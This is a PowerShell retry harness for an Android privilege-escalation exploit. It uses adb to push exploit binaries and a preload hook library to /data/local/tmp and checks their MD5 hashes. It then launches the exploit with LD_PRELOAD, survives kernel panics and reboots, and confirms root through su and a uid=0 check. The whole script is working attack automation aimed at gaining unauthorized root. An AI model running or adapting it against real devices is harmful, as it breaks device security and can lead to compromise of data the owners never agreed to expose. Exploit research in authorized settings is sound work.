# loop_run.ps1 - serial retry loop. Stops the moment root is verified; never overlaps runs.
param(
    [int]$MaxTries = 8,
    [string]$Adb = 'adb',
    [string]$Serial = '<SERIAL>'
)
$ErrorActionPreference = 'Continue'
$tools = Join-Path $PSScriptRoot 'root226'
$stamp = Get-Date -Format 'MMdd_HHmmss'

function Dev { return [bool]((& $Adb devices 2>$null) -match "$Serial\s+device") }
function WaitDev([int]$t = 300) {
    $s = 0
    while ($s -lt $t) { if (Dev) { return $true }; Start-Sleep 5; $s += 5; & $Adb start-server 2>$null | Out-Null }
    return $false
}
function Sh([string]$c) { return (& $Adb -s $Serial shell $c 2>&1) -join "`n" }

if (-not (WaitDev 60)) { Write-Host "no device"; exit 1 }

for ($try = 1; $try -le $MaxTries; $try++) {
    Write-Host "=== attempt $try/$MaxTries ===" -ForegroundColor Yellow
    if (-not (WaitDev 300)) { Write-Host "device lost"; continue }

    # settle
    $good = 0; $ok = $false
    for ($i = 0; $i -lt 45; $i++) {
        $up = [int]((Sh "cut -d. -f1 /proc/uptime").Trim() -replace '\D', '')
        $la = [double]((Sh "cut -d' ' -f1 /proc/loadavg").Trim())
        if ($up -ge 180 -and $la -lt 3.0) { $good++ } else { $good = 0 }
        Write-Host ("    up={0}s load={1} streak={2}" -f $up, $la, $good)
        if ($good -ge 2) { $ok = $true; break }
        Start-Sleep 10
    }
    if (-not $ok) { Write-Host "[!] not settled"; continue }

    # push + md5
    $pushOk = $true
    foreach ($f in @('profile.bin', 'libhookfd.so', 'ksud', 'rootd', 'su', 'lspriv_test')) {
        $local = Join-Path $tools $f
        $want = (Get-FileHash $local -Algorithm MD5).Hash.ToLower()
        $goodpush = $false
        for ($k = 0; $k -lt 3; $k++) {
            & $Adb -s $Serial push $local "/data/local/tmp/$f" 2>&1 | Out-Null
            if ((Sh "md5sum /data/local/tmp/$f").Trim() -match $want) { $goodpush = $true; break }
            Start-Sleep -Milliseconds 300
        }
        if (-not $goodpush) { Write-Host "[!] push bad: $f"; $pushOk = $false }
    }
    if (-not $pushOk) { continue }

    Sh "cd /data/local/tmp; chmod 755 ksud rootd su lspriv_test; chmod 644 profile.bin libhookfd.so; rm -f run.log root_evidence.txt rootd.sock; sync" | Out-Null
    Sh "cd /data/local/tmp; nohup sh -c 'LD_PRELOAD=./libhookfd.so ./lspriv_test --load-prebuilt-profile ./profile.bin > run.log 2>&1' >/dev/null 2>&1 &" | Out-Null
    Write-Host "    launched"

    $completed = $false
    for ($i = 0; $i -lt 80; $i++) {
        Start-Sleep 4
        if (-not (Dev)) { Write-Host "    [drop] panic -> reboot" -ForegroundColor DarkYellow; WaitDev 300 | Out-Null; break }
        $tail = Sh "cd /data/local/tmp; tail -2 run.log 2>/dev/null"
        if ($tail -match 'exploit complete|temporary root ready') { $completed = $true; break }
        if ($tail -match 'cannot load profile|unsupported component') { Write-Host "    [!] $tail"; break }
    }
    Sh "cd /data/local/tmp; cat run.log 2>/dev/null" | Out-File "$PSScriptRoot\run_$stamp`_$try.log" -Encoding utf8

    if (-not $completed) { Write-Host "    did not complete"; continue }

    # root is live right now: verify immediately, several ways
    $ev = Sh "cd /data/local/tmp; cat root_evidence.txt 2>/dev/null"
    $su = Sh "/data/local/tmp/su -c 'id -u' 2>/dev/null"
    $enf = Sh "getenforce"
    Write-Host "    getenforce=$($enf.Trim())"
    Write-Host "    su id -u -> [$($su.Trim())]"
    if (($su.Trim() -match '(?m)^\s*0\s*$') -or ($ev -match 'uid=0')) {
        Write-Host "[+] ROOT ACHIEVED (attempt $try)" -ForegroundColor Green
        Sh "cd /data/local/tmp; cat root_evidence.txt" | Out-File "$PSScriptRoot\evidence_$stamp.txt" -Encoding utf8
        exit 0
    }
    Write-Host "    exploit ok but root not usable"; 
}
Write-Host "[x] no root after $MaxTries" -ForegroundColor Red
exit 1